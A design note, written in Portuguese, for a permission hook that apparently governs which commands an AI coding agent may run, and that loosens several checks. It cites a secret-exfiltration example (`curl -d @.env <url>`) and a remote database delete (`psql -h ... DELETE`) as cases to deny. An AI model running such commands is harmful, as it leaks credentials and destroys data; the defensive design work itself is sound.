# Design — Hook libera ou nega em vez de perguntar

## Context

As decisões estão em `item_findings`, `protected_push` e `evaluate` (`python/aifw/hooks.py`) e em `decide_action` (`python/aifw/permissions.py`). Desde 27/12, os únicos pedidos registrados que ainda existem hoje foram 2 pushes para um repositório de teste local.

## Approach

Trocar o nível de cada achado, sem chave nova de configuração. Quem quiser outra regra usa os valores que já existem: `remoteMutation: autonomous` libera e `human-approval` pergunta; `externalServices.writes: human-approval` pergunta; `productionDeployment: human-approval` pergunta.

## Decisions

- A regra vale para todos os projetos. Sem Multica, quem mergeia é a pessoa, no GitHub ou no terminal dela.
- Com a escrita externa livre, `curl -d @.env <url>` rodaria sem objeção: hoje só a allowlist o segura. Por isso o hook nega segredo citado junto de escrita externa ou publicação.
- Exclusão em banco remoto vira `filesystem-write` destrutivo com `database=True` e é negada, também com o serviço na allowlist. Hoje `psql -h <servidor> -c "DELETE ..."` roda sem pergunta, então esta parte fica mais rígida que a `main`. Destino em variável (`psql "$DATABASE_URL"`) conta como remoto.
- `DROP`/`TRUNCATE` citados numa busca, num texto do `git` ou do `gh` ou em outro comando de leitura deixam de contar: negar a citação travaria trabalho legítimo.
- O push negado por destino desconhecido diz o comando que resolve (`git push <remoto> <branch>` ou `git remote set-head <remoto> --auto`).

## Risks and rollback

- Aceitos: `ssh`, `curl -X POST` e `DELETE` para qualquer servidor rodam sem confirmação, salvo exclusão em banco de dados; `UPDATE` em banco remoto também roda, e sobrescreve dados; um pacote publicado não volta atrás; `gh release create` cria uma tag, embora o push de tag seja negado.
- A allowlist deixa de limitar escrita em dados `public` e `internal`.
- Rollback: reverter o PR; não há dado a migrar.
